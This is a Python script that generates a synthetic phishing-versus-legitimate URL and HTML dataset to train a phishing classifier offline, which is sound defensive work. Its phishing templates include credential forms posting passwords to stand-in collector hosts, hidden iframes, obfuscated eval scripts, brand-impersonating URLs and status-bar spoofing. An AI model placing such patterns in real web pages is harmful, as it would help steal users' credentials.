"""Generate a SYNTHETIC phishing/legitimate dataset (url, html, label).

This exists only so the pipeline runs end-to-end offline. The URLs are made
up and the resulting accuracy will NOT reflect real-world performance. For a
real model, supply a real labelled CSV (see README: PhishTank / OpenPhish for
phishing, Tranco / Majestic Million for legitimate sites).

Label: 1 = phishing, 0 = legitimate.   Stdlib only.
"""
from __future__ import annotations

import argparse
import csv
import random
from pathlib import Path

WORDS = ("sun river blue stone green tech data cloud note book trade garden music "
         "photo travel health learn code market home city food movie sport news "
         "bright pixel orbit maple cedar atlas nova delta summit harbor").split()
BRANDS = ["paypal", "apple", "google", "microsoft", "amazon", "netflix", "facebook",
          "dropbox", "chase", "linkedin", "binance", "dhl"]
KEYS = ["login", "verify", "secure", "account", "update", "signin", "confirm", "banking",
        "billing", "recover"]
GOOD_TLDS = ["com", "org", "net", "edu", "io", "co.uk", "gov", "de", "in"]
BAD_TLDS = ["xyz", "top", "tk", "ml", "ga", "click", "work", "icu", "buzz", "link"]
SHORT = ["bit.ly", "tinyurl.com", "cutt.ly", "rb.gy"]


def rw(r, n=1, sep=""):
    return sep.join(r.choice(WORDS) for _ in range(n))


def legit_url(r: random.Random) -> str:
    scheme = "https" if r.random() < 0.9 else "http"
    host = f"{r.choice(['www.', '', 'blog.', 'docs.', 'shop.'])}{rw(r, r.choice([1, 1, 2]))}.{r.choice(GOOD_TLDS)}"
    path = "/" + "/".join(rw(r, r.choice([1, 2]), "-") for _ in range(r.choice([0, 1, 2, 3])))
    if r.random() < 0.4:
        path += f"/{rw(r)}-{r.randint(1, 9999)}.html"
    if r.random() < 0.25:
        path += f"?id={r.randint(1, 9999)}&ref={rw(r)}"
    if r.random() < 0.07:  # legit sites also have login pages
        path = f"/{r.choice(['login', 'account', 'signin'])}"
    return f"{scheme}://{host}{path}"


def phish_url(r: random.Random) -> str:
    kind = r.choices(["brand_sub", "keyword_domain", "ip", "short", "at", "long", "clean"],
                     weights=[24, 22, 10, 6, 5, 13, 20])[0]
    b, k = r.choice(BRANDS), r.choice(KEYS)
    tld = r.choice(BAD_TLDS if r.random() < 0.6 else GOOD_TLDS)
    if kind == "brand_sub":
        return f"{r.choice(['http', 'https'])}://{b}.{k}.{rw(r)}-{r.randint(10, 99)}.{tld}/{k}/{rw(r)}.php"
    if kind == "keyword_domain":
        return f"{r.choice(['http', 'https'])}://{b}-{k}-{rw(r)}.{tld}/{k}?session={r.randint(10**5, 10**9)}"
    if kind == "ip":
        ip = ".".join(str(r.randint(1, 254)) for _ in range(4))
        return f"http://{ip}/{b}/{k}/index.php?id={r.randint(1, 99999)}"
    if kind == "short":
        return f"http://{r.choice(SHORT)}/{''.join(r.choices('abcdefghijkmnpqrstuvwxyz23456789', k=7))}"
    if kind == "at":
        return f"http://www.{b}.com@{rw(r, 2)}.{tld}/{k}"
    if kind == "long":
        sub = ".".join(rw(r) for _ in range(r.randint(3, 5)))
        return f"http://{sub}.{rw(r, 2, '-')}.{tld}/{k}/{rw(r, 3, '-')}/{k}.html?token={''.join(r.choices('abcdef0123456789', k=24))}"
    # "clean": hard case, looks like an ordinary site (content features must catch it)
    return f"https://www.{rw(r, 2)}.{r.choice(['com', 'net', 'org'])}/{r.choice(['', 'portal/', 'user/'])}{rw(r)}"


def legit_html(r: random.Random, host: str) -> str:
    links = "".join(f'<a href="/{rw(r)}">{rw(r)}</a>' for _ in range(r.randint(3, 12)))
    ext = "".join(f'<a href="https://{rw(r)}.com/">x</a>' for _ in range(r.randint(0, 3)))
    form = ""
    if r.random() < 0.35:
        pw = '<input type="password" name="pw">' if r.random() < 0.3 else ""
        form = f'<form action="/{r.choice(["search", "login", "subscribe"])}"><input name="q">{pw}</form>'
    scripts = '<script src="/static/app.js"></script>' * r.randint(0, 3)
    return (f'<html><head><title>{rw(r, 2, " ").title()}</title>'
            f'<link rel="icon" href="/favicon.ico">{scripts}</head><body>{links}{ext}{form}</body></html>')


def phish_html(r: random.Random, host: str) -> str:
    # Some phishing pages deliberately mimic legitimate markup.
    if r.random() < 0.18:
        return legit_html(r, host) .replace("</body>",
            '<form action="https://collector.%s.%s/post.php"><input type="password" name="p"></form></body>'
            % (rw(r), r.choice(BAD_TLDS)))
    title = f"<title>{r.choice(BRANDS).title()} - {r.choice(KEYS).title()}</title>" if r.random() < 0.7 else ""
    action = r.choice(['', '#', 'about:blank', f'https://{rw(r)}.{r.choice(BAD_TLDS)}/post.php',
                       'mailto:drop@example.net', 'verify.php'])
    ext_res = "".join(f'<img src="https://cdn.{rw(r)}.com/{rw(r)}.png">' for _ in range(r.randint(1, 6)))
    extras = []
    if r.random() < 0.4:
        extras.append('<iframe src="https://%s.%s/f" width="0" height="0"></iframe>' % (rw(r), r.choice(BAD_TLDS)))
    if r.random() < 0.4:
        extras.append('<script>document.addEventListener("contextmenu",function(e){e.preventDefault()});</script>')
    if r.random() < 0.3:
        extras.append('<script>eval(unescape("%61%6c%65%72%74"));window.open("//x")</script>')
    if r.random() < 0.3:
        extras.append('<a href="#" onmouseover="window.status=\'https://%s.com\'">link</a>' % rw(r))
    anchors = '<a href="#">Forgot?</a><a href="javascript:void(0)">Help</a>' * r.randint(1, 3)
    return (f'<html><head>{title}</head><body><form action="{action}">'
            f'<input name="user"><input type="password" name="pass"><input type="hidden" name="t" value="1">'
            f'</form>{anchors}{ext_res}{"".join(extras)}</body></html>')


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--n", type=int, default=6000, help="total rows (balanced)")
    ap.add_argument("--noise", type=float, default=0.02, help="fraction of flipped labels")
    ap.add_argument("--seed", type=int, default=42)
    ap.add_argument("--out", default=str(Path(__file__).resolve().parents[1] / "data" / "sample_dataset.csv"))
    a = ap.parse_args()
    r = random.Random(a.seed)

    rows = []
    for i in range(a.n):
        label = i % 2
        url = phish_url(r) if label else legit_url(r)
        host = url.split("//", 1)[-1].split("/", 1)[0]
        html = phish_html(r, host) if label else legit_html(r, host)
        if r.random() < a.noise:
            label = 1 - label
        rows.append((url, html, label))
    r.shuffle(rows)

    out = Path(a.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    with out.open("w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["url", "html", "label"])
        w.writerows(rows)
    print(f"Wrote {len(rows)} rows -> {out}")


if __name__ == "__main__":
    main()

